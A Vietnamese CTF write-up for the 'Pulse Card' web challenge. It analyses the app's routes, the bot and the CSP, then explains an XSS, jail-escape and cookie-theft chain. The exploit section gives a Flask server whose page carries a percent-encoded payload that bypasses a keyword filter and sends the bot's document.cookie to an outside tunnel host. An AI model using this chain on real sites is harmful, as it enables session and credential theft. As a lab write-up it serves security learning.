# Pulse Card

Category: Web exploit

Difficult: Gold-III

Exploit chains: XSS + Jail Escape + Cookie Theft

------
## Analysis
### app.py
`TOKENS`: biến toàn cục, dạng dict lưu trữ dạng key - value
`current_sid`:
  + Lấy ra giá trị sid trong cookie
  + nếu không có trả về sid giá trị ngẫu nhiên
`attach_sid`:
  + Trả về header set-cookie với value là sid trong response
`widget_for_sid`:
  + kiểm tra xem tên file, sid được truyền vào có phải là property của WIDGETS không
`/export`:
  + gọi hàm `current_sid` gán vào sid
  + lấy giá trị trong header `X-Card-Token` đặt vào biến token 
  + Tìm giá trị của key token trong `TOKENS` và so sánh với sid, nếu khác sẽ báo bad token
  + Kiểm tra xem giá trị của request header `Content-Type` có phải là `application/javascript` không
  + Lấy hết toàn bộ data trong phần body(dạng raw) lưu vào 1 file .js tên random
  + Lưu vào WIDGETS(key-value) với key là tên file js còn value là sid 
  + Response trả về tên file js đồng thời gọi hàm `attach_sid`
`/preview`:
  + gọi hàm `current_sid` gán vào sid 
  + tạo random token
  + lưu key là token và value là sid trong `TOKENS`
  + response là render preview.html trong đó có trả về chuỗi token(trong preview.html có thẻ <script> tạo property CARD_TOKEN thuộc object window với giá trị là token)
  + Gán thêm header [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy)
  + Từ  /preview, XMLHttpRequest(AJAX), WebSocket, fetch(), <a ping>hoặc EventSource chỉ cho fetch tới same-origin
`/review`:
  + gọi hàm `current_id` gán vào sid
  + lấy giá trị từ param `widget` gán vào widget_name
  + kiểm tra xem tên file có hợp lệ
  + widget_for_sid để kiểm tra xem file mà user input có sở hữu hợp lệ không
  + tạo response bằng cách render review.html (trong review.html dùng thẻ <script> với thuộc tính src để mở file js)
  + gán thêm header [Content-Security-Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy)
  + Từ /review, XMLHttpRequest, WebSocket, fetch(), <a ping> được gửi request tới bất kỳ url nào trừ data: blob: filesystem: schemes
`/report`:
  + nhận giá trị truyền vào kiểm tra xem có bắt đầu bằng `http://` hoặc `https://` không
  + sẽ để bot(bot.py) nhận giá trị url
### bot.py
  + lưu giá trị của flag vào FLAG
  + khởi tạo bot webdriver.Chrome
  + cho bot get tới http://localhost:5000/review => load origin là `http://localhost:5000`
  + thêm cookie vào bot, gán giá trị FLAG vào cookie, cookie chỉ có giá trị ở path /review có nghĩa là chỉ khi bot truy cập vào http://localhost:5000/review mới có cookie
  + sau đó bot truy cập url do người dùng truyền vào /report trong app.py
### preview.html
  + tạo property CARD_TOKEN thuộc object window với giá trị là token
  + lắng nghe [postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) từ trang có origin là null
  + đưa vào hàm run() để kiểm tra xem data nhận được có chứa từ trong black list không, nếu không thì dùng Function + with(jail) để thực thi code
## Vulnerability hunting
  + dễ thấy: để lấy được flag -> đọc cookie của bot -> bot truy cập vào /review. Tuy nhiên để đọc được cookie khi bot truy cập vào review cần thực thi được mã js và gửi tới server của attacker
  + vậy cần tìm điểm có thể chạy được js trong hệ thống -> /review (vì <script> với thuộc tính src mở file js sẽ thực thi câu lệnh js bên trong) -> cần phải upload file js - /export -> Tuy nhiên để upload được file js phải sở hữu 1 property trong TOKENS
  + để có được property trong TOKENS cần truy cập /preview vì nó sẽ trả về token trong response và sid sẽ có trong header set-cookie(browser sẽ ghi nhớ cookie, giá trị và tự động thêm trong cách request tiếp theo)
  + Nói thêm:
    + nếu mọi người truy cập vào /preview để lấy giá trị token trong response rồi upload file js thì dù bạn có thành công bot cũng không thể truy cập qua /review và thực thi file js vì không có sid của bạn
    + nếu mọi người truy cập vào /preview để lấy giá trị token trong response rồi setup 1 file html trên server để lừa bot thực hiện upload với token lấy thì cũng không được vì trong các broswer hiện đại cookie là 1 trong những [header bị cấm thay đổi trong quá trình yêu cầu](https://developer.mozilla.org/en-US/docs/Glossary/Forbidden_request_header) 
  + sau khi truy cập /preview làm thế nào để thực thi và truy cập các, xem lại preview.html có thể thấy /preview có lắng nghe [window.postMessage](https://developer.mozilla.org/en-US/docs/Web/API/Window/postMessage) và thực thi data
  + Để postMessage cần dùng window.open() để load trang mới -> cần thực thi được js
  + để khởi attack cần có điểm khởi đầu thực js -> tự host 1 file html set content-type: text/html để driver.get(url) truy cập và thực thi mã js
  + Tiếp theo để giải quyết các hạn chế trong /preview.html cần nghiên cứu các [giá trị thuộc tính sandbox của iframe](https://developer.mozilla.org/en-US/docs/Web/HTML/Reference/Elements/iframe)
  + chúng ta cần sử dụng 3 thuộc tính của sandbox là: allow-script(Cho phép trang web thực hiện các script), allow-popups(cho phép mở cửa sổ mới), allow-popups-to-escape-sandbox(mở một ngữ cảnh duyệt web mới mà không buộc áp dụng các biện pháp bảo mật cho tài liệu đó - nếu không cửa số mới sẽ thừa hưởng từ cha bao gồm của origin)
  + tuy nhiên trong data truyền vào /preview.html có filter các từ nhạy cảm như: script, window, onload .v.v.v, chúng ta có thể sử dụng function [unescape](https://developer.mozilla.org/en-US/docs/Web/JavaScript/Reference/Global_Objects/unescape)(tuy nhiên hàm này chỉ có thể sử dụng ở trong các broswer, không có trong js truyền thống)
  + Tiếp theo chỉ cần chút kiến thức về lập trình js để viết đoạn script truy cập từ /preview -> lấy token trong CARD_TOKEN trong trang đã load -> upload file trong /export -> truy cập vào /review để có cookie và kích hoạt file js đã upload -> đọc cookie về gửi về phía server
## Exploit
  + Mọi người có thể tham khảo setup server của tôi:
```
import flask
app = flask.Flask(__name__)
@app.route('/test.html')
def index():
    header = {'Content-Type': 'text/html'}
    payload = (
       '<!DOCTYPE html>'
        '<html>'
        '<body>'
        '<iframe sandbox="allow-scripts allow-popups allow-popups-to-escape-sandbox" srcdoc="<!DOCTYPE html><html><body><script>var w = window.open(&quot;http://localhost:5000/preview&quot;);setTimeout(function(){w.postMessage(&quot;[][&apos;con&apos;+&apos;structor&apos;][&apos;con&apos;+&apos;structor&apos;](unescape(&apos;%66%65%74%63%68%28%27%68%74%74%70%3a%2f%2f%6c%6f%63%61%6c%68%6f%73%74%3a%35%30%30%30%2f%65%78%70%6f%72%74%27%2c%20%7b%6d%65%74%68%6f%64%3a%20%27%50%4f%53%54%27%2c%20%68%65%61%64%65%72%73%3a%20%7b%27%43%6f%6e%74%65%6e%74%2d%54%79%70%65%27%3a%20%27%61%70%70%6c%69%63%61%74%69%6f%6e%2f%6a%61%76%61%73%63%72%69%70%74%27%2c%20%27%58%2d%43%61%72%64%2d%54%6f%6b%65%6e%27%3a%20%43%41%52%44%5f%54%4f%4b%45%4e%7d%2c%20%62%6f%64%79%3a%20%27%66%65%74%63%68%28%5c%22%68%74%74%70%73%3a%2f%2f%72%61%6e%67%65%2d%66%6c%79%69%6e%67%2d%70%6f%6c%69%73%68%65%64%2d%63%68%61%69%6e%2e%74%72%79%63%6c%6f%75%64%66%6c%61%72%65%2e%63%6f%6d%2f%3f%66%6c%61%67%3d%5c%22%2b%64%6f%63%75%6d%65%6e%74%2e%63%6f%6f%6b%69%65%29%27%7d%29%2e%74%68%65%6e%28%72%20%3d%3e%20%72%2e%74%65%78%74%28%29%29%2e%74%68%65%6e%28%6e%61%6d%65%20%3d%3e%20%7b%77%69%6e%64%6f%77%2e%6c%6f%63%61%74%69%6f%6e%3d%27%68%74%74%70%3a%2f%2f%6c%6f%63%61%6c%68%6f%73%74%3a%35%30%30%30%2f%72%65%76%69%65%77%3f%77%69%64%67%65%74%3d%27%2b%6e%61%6d%65%7d%29%3b&apos;))()&quot;,&quot;*&quot;)},1000)</script></body></html>">'
        '</iframe>'
        '</body>'
        '</html>'	
    )
    return flask.Response(payload, headers=header)
if __name__ == '__main__':
    app.run(host='0.0.0.0', port=4444)
```
  + chạy đoạn python, dùng cloudflare tunnel/ngrok để tạo public ip
  + gửi tới /report với url độc hại
  + lấy flag

    <img width="1919" height="790" alt="screenshot_blurred" src="https://github.com/user-attachments/assets/14791115-6dbf-4b62-a1ca-b4399a0dd799" />


